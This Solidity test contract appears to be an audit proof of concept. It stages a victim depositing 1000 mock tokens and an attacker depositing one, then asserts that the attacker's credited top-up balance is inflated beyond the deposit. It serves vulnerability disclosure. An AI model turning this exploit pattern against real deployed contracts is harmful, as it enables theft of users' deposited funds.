// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Owner configures payment token and agent-creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim tops up a large balance, leaving value in the protocol
        address victim = address(0xBEEF);
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.userTopUp(address(mockToken), 1000e18);
        vm.stopPrank();

        // Attacker deposits only 1 token
        address attacker = address(0xA77AC);
        _attacker(attacker);
        mockToken.mint(attacker, 1);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // Claimed bug: credit derived from contract balance, not deposit
        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        assertGt(credited, 1, "attacker credit inflated beyond deposit");
    }
}
